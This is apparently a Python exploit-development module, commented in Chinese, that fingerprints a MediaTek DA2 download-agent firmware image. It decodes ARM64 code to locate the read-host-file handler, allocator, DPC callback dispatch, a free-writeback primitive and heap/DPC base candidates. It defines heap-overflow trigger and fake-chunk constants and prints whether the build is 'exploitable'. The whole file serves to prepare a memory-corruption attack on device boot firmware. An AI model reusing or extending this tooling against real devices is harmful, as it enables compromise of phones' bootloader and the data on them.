"""DA2 二进制指纹引擎 v2: 自适应推导利用偏移 (不硬编码机型/地址表)。

实测校准过的推导链 (DA_BR MT6989 2023-12-27, 链接基址 = DA 头 region 表声明的 0x40000000):
  read_host_file : 含 CMD:DOWNLOAD-FILE 的 XML host 模板实例精确 adrp+add 引用 → fn_start
  allocator      : 读函数内 `add x?,x?,#4` + 邻近 bl → malloc
  dpc_dispatch   : ldr x?,[x?,#imm≤16] + cbz/cbnz 同寄存器 + blr (众数模式)
  free_writeback : str x?,[x?,#imm] 写回原语候选 (文章精确形态 str x1,[x0,#0x10]
                   为特定版本; 此处泛化并标注精确/泛化)
  dpc_base       : LK DPC 结构为运行时 malloc — 静态输出字面量池/数据段候选
  heap_base      : LK 堆池运行时分配 — "Enter 2nd-DA" 引用链确认 init 路径
基址确定: 优先用 DA 头 region 表声明的加载地址 (外部证据), 无声明时退回指针
  包含性搜索 / 64K 页众数。众数页不是基址 — 代码指针聚集在 .text 中段。
判定: 4 项静态核心全中 + 2 项运行时项有候选 → 可利用; 串口观测补绝对值。
"""

import struct
import collections

WORD = 4

HEAP_MAGIC = 0x68656170
TRIGGER_LENGTH = 0xFFFFFFFC
NOP64 = 0xD503201F

# 文章 §2.2 结构常量 (由分配头宽度唯一决定)
A64 = {"hdr": 16, "user_min": 8, "fake_off": 8, "cb_off": 0x10, "size_q": "Q"}
A32 = {"hdr": 12, "user_min": 4, "fake_off": 4, "cb_off": 0xC, "size_q": "I"}


def _sext(v, bits):
    m = 1 << (bits - 1)
    return (v ^ m) - m


def words(data):
    return struct.unpack_from(f"<{len(data) // WORD}I", data, 0)


# ---------------------------------------------------------------- 指令解码

def is_adrp(w):
    return (w & 0x9F000000) == 0x90000000


def adrp_page(off, w):
    immlo = (w >> 29) & 3
    immhi = (w >> 5) & 0x7FFFF
    return (off & ~0xFFF) + (_sext((immhi << 2) | immlo, 21) << 12)


def is_add_imm(w):
    return (w & 0xFF000000) == 0x91000000


def add_fields(w):
    return ((w >> 10) & 0xFFF, (w >> 5) & 0x1F, w & 0x1F)


def is_bl(w):
    return (w & 0xFC000000) == 0x94000000


def bl_target(off, w):
    return off + _sext(w & 0x3FFFFFF, 26) * WORD


def is_b(w):
    return (w & 0xFC000000) == 0x14000000


def b_target(off, w):
    return off + _sext(w & 0x3FFFFFF, 26) * WORD


def is_ldr64(w):
    return (w & 0xFFC00000) == 0xF9400000


def ldr64_fields(w):
    return (w & 0x1F, (w >> 5) & 0x1F, ((w >> 10) & 0xFFF) * 8)


def is_str64(w):
    return (w & 0xFFC00000) == 0xF9000000


def str64_fields(w):
    return (w & 0x1F, (w >> 5) & 0x1F, ((w >> 10) & 0xFFF) * 8)


def is_cbz(w):
    return (w & 0x7E000000) == 0x34000000


def is_blr(w):
    return (w & 0xFFFFFC1F) == 0xD63F0000


def is_mov_reg64(w):
    return (w & 0xFFE0FFE0) == 0xAA0003E0


def is_movz64(w):
    return (w & 0xFFE00000) == 0xD2800000


def is_movk64(w):
    return (w & 0xFFE00000) == 0xF2800000


def movz_fields(w):
    return ((w >> 5) & 0xFFFF, (w >> 21) & 3, w & 0x1F)


def is_paciasp(w):
    return w in (0xD503233F, 0xD503237F)


def is_stp_x29x30(w):
    # stp x29,x30,[sp,#imm] (pre-index 0xA98... / offset 0xA90...), x29=29 x30=30
    if (w & 0xFFC00000) not in (0xA9000000, 0xA9800000):
        return False
    return (w & 0x1F) == 29 and ((w >> 10) & 0x1F) == 30 and ((w >> 5) & 0x1F) == 31


def is_sub_sp(w):
    return (w & 0xFF000000) == 0xD1000000 and ((w >> 5) & 0x1F) == 31 \
        and (w & 0x1F) == 31 and ((w >> 10) & 0xFFF) >= 0x40


# ---------------------------------------------------------------- 结构扫描

class Code:
    """DA2 代码区: 预扫描 adrp+add 严格配对与目标计算。"""

    def __init__(self, data):
        self.data = data
        self.ws = words(data)
        self.n = len(self.ws)
        self.pairs = self._scan_pairs()

    def _scan_pairs(self):
        out = []
        ws, n = self.ws, self.n
        for i in range(n):
            w = ws[i]
            if not is_adrp(w):
                continue
            rd = w & 0x1F
            for j in range(i + 1, min(i + 4, n)):
                wj = ws[j]
                if is_add_imm(wj) and ((wj >> 5) & 0x1F) == rd:
                    out.append((i, j, rd, (wj >> 10) & 0xFFF))
                    break
                if (wj & 0x1F) == rd:
                    break
                if is_adrp(wj) or is_bl(wj):
                    break
        return out

    def adrp_target(self, i):
        return adrp_page(i * WORD, self.ws[i])

    def next_bl(self, off):
        for i in range(off // WORD + 1, self.n):
            if is_bl(self.ws[i]):
                return i * WORD, self.ws[i]
        return -1, 0


    def fn_start(self, off):
        ws = self.ws
        lo = max(0, off // WORD - 400)
        for i in range(off // WORD, lo, -1):
            w = ws[i]
            if is_paciasp(w) or is_stp_x29x30(w) or is_sub_sp(w):
                return i * WORD
        return off & ~0xF

    def string_instances(self, s):
        out, p = [], self.data.find(s)
        while p >= 0:
            out.append(p)
            p = self.data.find(s, p + 1)
        return out

    def xrefs(self, s, pre=32, post=48, exact_only=False):
        """串引用: target 精确命中串实例 (强) 或窗口覆盖 (弱)。
        返回 [(adrp_off, target)]，精确在前。"""
        strong, weak = [], []
        insts = set(self.string_instances(s))
        for i, _j, _rd, imm in self.pairs:
            t = self.adrp_target(i) + imm
            if not (0 <= t < len(self.data)):
                continue
            if t in insts:
                strong.append((i * WORD, t))
            elif not exact_only and s in self.data[max(0, t - pre):t + len(s) + post]:
                weak.append((i * WORD, t))
        return strong + weak


    def calibrate_base(self, declared=None):
        """代码空间指针 (4B 对齐) → (链接基址, 命中指针数, 来源)。

        判据按优先级:
        1. 声明基址可用 (调用方从 DA 头 region 表读到): 校验 >50% 指针落在
           [declared, declared+len) 内, 通过就直接采用 — 这是唯一有外部证据的答案。
        2. 否则做包含性搜索: 取页基址使 >=90% 指针落在 [base, base+len) 内,
           取满足条件的最小页基址 (镜像首址, 不是指针分布的中心)。
        3. 兜底: 4B 步进按值去重后的 64K 页众数, 要求同页值落在一个 2MB 窗口内
           (函数指针表特征), 否则换下一页 — 排除散数据凑巧同页。此路径标 guess。
        注意: 众数页不等于镜像基址。代码指针天然聚集在 .text 中段, 众数会落在
        镜像中部 (本样本 +0x50000), 直接把众数页当基址会让所有推导 VA 越界。
        """
        bypage = collections.defaultdict(set)
        for off in range(0, len(self.data) - 8, 4):
            v = struct.unpack_from("<Q", self.data, off)[0]
            if 0x40000000 <= v <= 0x7F000000 and v % 4 == 0:
                bypage[v >> 16].add(v)
        vals = {v for s in bypage.values() for v in s}
        if not vals:
            return None, 0, "none"
        n = len(self.data)
        if declared is not None:
            inside = sum(1 for v in vals if declared <= v < declared + n)
            if inside * 2 > len(vals):
                return declared, inside, "declared"
        for page in sorted({v >> 16 for v in vals}):
            base = page << 16
            inside = sum(1 for v in vals if base <= v < base + n)
            if inside * 10 >= len(vals) * 9:
                return base, inside, "containment"
        cnt = {page: len(s) for page, s in bypage.items()}
        for page in sorted(cnt, key=lambda p: -cnt[p])[:8]:
            c = cnt[page]
            if c < 20:
                break
            s = bypage[page]
            if max(s) - min(s) < 0x200000:
                # 众数页只是指针聚集处, 不是镜像首址 (见上方 docstring)。标 guess,
                # 让 summarize/derive 把基于它的 VA 当不可信输出。
                return page << 16, c, "guess"
        return None, 0, "none"

# ---------------------------------------------------------------- 指纹推导

def derive(data, base_va=None, declared_base=None):
    """推导指纹。declared_base = DA 头 region 表声明的加载地址 (若有, 优先于猜测)。"""
    c = Code(data)
    if base_va is not None:
        source = "caller"
    else:
        base_va, _n, source = c.calibrate_base(declared_base)
    if base_va is None:
        base_va, source = 0, "none"
    fp = {"base_va": base_va, "base_source": source}

    # 1. read_host_file: 含 DOWNLOAD-FILE 的 XML host 模板实例 → 精确引用 → 函数
    rhf = None
    for inst in c.string_instances(b'<?xml version="1.0" encoding="utf-8"?><host>'):
        chunk = data[inst:inst + 0x180]
        if b"DOWNLOAD-FILE" in chunk:
            xr = c.xrefs(b'<?xml version="1.0" encoding="utf-8"?><host>', exact_only=True)
            for off, t in xr:
                if t == inst:
                    fn = c.fn_start(off)
                    rhf = {"hit": True, "method": "xml-host-template exact xref",
                           "off": fn, "va": base_va + fn, "xref_off": off, "str_off": inst}
                    break
            if rhf:
                break
    if rhf is None:
        # 回退: 仅在含 XML host 上下文的窗口里接受 DOWNLOAD-FILE 引用
        for off, t in c.xrefs(b"DOWNLOAD-FILE"):
            window = data[max(0, t - 0x100):min(len(data), t + 0x100)]
            if b"<?xml" not in window and b"<host>" not in window:
                continue
            fn = c.fn_start(off)
            rhf = {"hit": True, "method": "DOWNLOAD-FILE window xref (fallback)",
                   "off": fn, "va": base_va + fn, "xref_off": off}
            break
        if rhf is None:
            rhf = {"hit": False, "method": "xml-host-template exact xref"}
    fp["read_host_file"] = rhf

    # 2. allocator: 读函数内 add-imm4 + 邻近 bl
    if rhf["hit"]:
        fi = rhf["off"] // WORD
        alloc = None
        for i in range(fi, min(fi + 512, c.n)):
            if is_add_imm(c.ws[i]) and add_fields(c.ws[i])[0] == 4:
                for j in range(i + 1, min(i + 8, c.n)):
                    if is_bl(c.ws[j]):
                        alloc = bl_target(j * WORD, c.ws[j])
                        break
                if alloc:
                    break
        fp["allocator"] = {"hit": alloc is not None, "method": "add-imm4+bl",
                           "off": alloc, "va": base_va + alloc if alloc else None}
    else:
        fp["allocator"] = {"hit": False, "method": "add-imm4+bl"}

    # 3. dpc_dispatch: ldr+cbz/cbnz+blr 众数模式
    pats = collections.defaultdict(list)
    for i in range(c.n - 2):
        w = c.ws[i]
        if is_ldr64(w):
            rt, rn, imm = ldr64_fields(w)
            if imm > 0x10:
                continue
            w1, w2 = c.ws[i + 1], c.ws[i + 2]
            # CBZ 与 CBNZ 语义相反 (空则跳过 / 非空则跳过), 只有 CBZ 才是
            # "回调为空就不调用" 的派发形态; CBNZ 命中会把别的分支当派发点。
            # bit24 = 1 → CBNZ。
            if (is_cbz(w1) and not (w1 & 0x01000000)
                    and (w1 & 0x1F) == rt
                    and is_blr(w2) and ((w2 >> 5) & 0x1F) == rt):
                key = (rt, rn, imm)
                pats[key].append(i * WORD)
    disp = None
    disp_key = None
    if pats:
        disp_key, offs = max(pats.items(), key=lambda kv: len(kv[1]))
        disp = offs[0]
    fp["dpc_dispatch"] = {"hit": disp is not None,
                          "method": f"ldr/cbz/blr pattern {disp_key}",
                          "off": disp, "va": base_va + disp if disp else None,
                          "occurrences": len(pats[disp_key]) if disp_key else 0}

    # 4. free 写回原语: str x?,[x?,#imm≤0x18] 且前 32 字内同一基址寄存器被 ldr 读过
    #    (读写同一个结构才算写回原语; 只要求"附近有任意 ldr"会把 261 条普通
    #     结构体存字段全算成候选 — 噪音淹没真实原语)
    exact_prim = None
    gen_prims = []
    for i, w in enumerate(c.ws):
        if not is_str64(w):
            continue
        rt, rn, imm = str64_fields(w)
        if rt == 31 or rn == 31 or imm > 0x18:
            continue
        for x in c.ws[max(0, i - 32):i]:
            if not is_ldr64(x):
                continue
            _rt, _rn, _imm = ldr64_fields(x)
            if _rn == rn and _imm <= 0x18:
                gen_prims.append(i * WORD)
                if (rt, rn, imm) == (1, 0, 0x10) and exact_prim is None:
                    exact_prim = i * WORD
                break
    gen_prim = gen_prims[0] if gen_prims else None
    fp["free_writeback"] = {
        "hit": gen_prim is not None,
        "method": ("str x1,[x0,#0x10] exact" if exact_prim is not None
                   else "str x?,[x?,#imm] general (article form absent in this build)"),
        "off": exact_prim if exact_prim is not None else gen_prim,
        # MISS 时必须为 None: base_va + 0 会打印成 "va=0x40000000", 看起来像
        # 在镜像首址找到了原语, 实际是 "没找到" 被写成了地址。
        "va": base_va + (exact_prim if exact_prim is not None else gen_prim)
              if (exact_prim is not None or gen_prim is not None) else None,
        "exact": exact_prim is not None,
        # 泛化判据: off 只是首个候选, 非确定答案; 候选 VA 全列表进 JSON 供动态确认
        "candidate_vas": [hex(base_va + o) for o in gen_prims[:32]],
        "candidates": len(gen_prims)}

    # 5. DPC 基址: 运行时结构 — 静态候选 = 字面量池/数据段大常量
    cands = []
    img_lo, img_hi = base_va, base_va + len(data)
    for off in range(0, len(data) - 8, 8):
        v = struct.unpack_from("<Q", data, off)[0]
        if not (0x08000000 <= v <= 0x7F000000) or v % 0x1000 or v == base_va:
            continue
        # 运行时堆在镜像之后: 落在镜像内的常量是 .text/.rodata 地址, 不是堆/DPC 候选
        if img_lo <= v < img_hi:
            continue
        cands.append(v)
    pool_cands = sorted(set(cands))[:4]
    fp["dpc_base"] = {"hit": bool(pool_cands) and fp["dpc_dispatch"]["hit"],
                      "method": "runtime (LK dpc malloc) — static pool candidates "
                                "(弱判据: 仅说明镜像外存在页对齐大常量且有派发点, "
                                "绝对地址需与 init 链堆范围/串口观测比对)",
                      "va": None, "candidates": [hex(x) for x in pool_cands]}

    # 6. 堆管理: "Enter 2nd-DA" 引用链 → init 函数 (堆池运行时分配)
    heap_chain = None
    xr = c.xrefs(b"Enter 2nd-DA")
    if xr:
        off, t = xr[0]
        bl1, w1 = c.next_bl(off)
        chain = [bl1]
        if bl1 >= 0:
            tgt = bl_target(bl1, w1)
            bl2, w2 = c.next_bl(tgt)
            if bl2 >= 0:
                chain.append(bl_target(bl2, w2))
        heap_chain = {"xref_off": off, "str_va": base_va + t,
                      "chain": [base_va + x for x in chain if x >= 0]}
    fp["heap_base"] = {"hit": bool(heap_chain and heap_chain["chain"]),
                       "method": "runtime pool — init chain via Enter-2nd-DA xref",
                       "va": None, "chain": heap_chain}

    # 附加项
    xr = c.xrefs(b"DPC CALL")
    fp["cmd_loop"] = {"hit": bool(xr), "method": "DPC CALL string va",
                      "va": base_va + xr[0][1] if xr else None}
    reg_cmd = None
    xr = c.xrefs(b"REBOOT")
    if xr:
        fn = c.fn_start(xr[0][0])
        bl1, w1 = c.next_bl(fn)
        if bl1 >= 0:
            reg_cmd = bl_target(bl1, w1)
    fp["reg_cmd"] = {"hit": reg_cmd is not None, "method": "REBOOT fn+bl",
                     "va": base_va + reg_cmd if reg_cmd else None}
    fp["sled"] = {"va": None, "note": "运行时由堆池推导 (文章: heap_base+90%)"}

    vp = []
    for pat, name in [
            (bytes.fromhex("E1F30291E8BF00B9"), "a64 0xBC stack-reuse"),
            (bytes.fromhex("0831941AE82F00B9"), "a64 w14 variant"),
            (bytes.fromhex("010050E10100A0210A10A0E17C008DE5"), "arm32 vuln")]:
        i = data.find(pat)
        vp.append({"name": name, "hit": i >= 0, "off": i})
    fp["vuln_patterns"] = vp

    fp["all_hit"] = all(fp[k]["hit"] for k in
                        ("read_host_file", "allocator", "dpc_dispatch",
                         "free_writeback", "dpc_base", "heap_base"))
    return fp


def summarize(fp):
    _src = {"declared": "DA 头 region 表", "containment": "指针包含性搜索 (无外部证据)",
            "guess": "页众数猜测 (不可信, VA 可能整体偏移)",
            "caller": "调用方指定", "none": "未确定"}.get(fp.get("base_source"), "未确定")
    lines = [f"base_va = {fp['base_va']:#x} ({_src})"]
    for k in ("read_host_file", "allocator", "dpc_dispatch", "free_writeback",
              "dpc_base", "heap_base", "reg_cmd", "cmd_loop"):
        f = fp[k]
        mark = "HIT " if f["hit"] else "MISS"
        va = f.get("va")
        extra = ""
        if k == "dpc_base" and f.get("candidates"):
            extra = " cands=" + ",".join(f["candidates"][:3])
        if k == "free_writeback":
            if not f.get("exact"):
                extra = " (泛化)"
            if f.get("candidates"):
                extra += f" cands={f['candidates']}"
        lines.append(f"[{mark}] {k:<16} {f['method']}"
                     + (f" va={va:#x}" if va else "") + extra)
    for v in fp["vuln_patterns"]:
        lines.append(f"[{'HIT ' if v['hit'] else 'MISS'}] vuln:{v['name']}"
                     + (f" off={v['off']:#x}" if v["off"] >= 0 else ""))
    if fp["vuln_patterns"] and not any(v["hit"] for v in fp["vuln_patterns"]):
        lines.append("       (vuln:* 为文章特定 build 的固定字节序列, "
                     "本样本不适用; 不影响 all_hit)")
    lines.append("判定: " + ("OK — 可利用 (运行时项需串口观测绝对值)"
                            if fp["all_hit"] else "MISSING — 终止"))
    return "\n".join(lines)
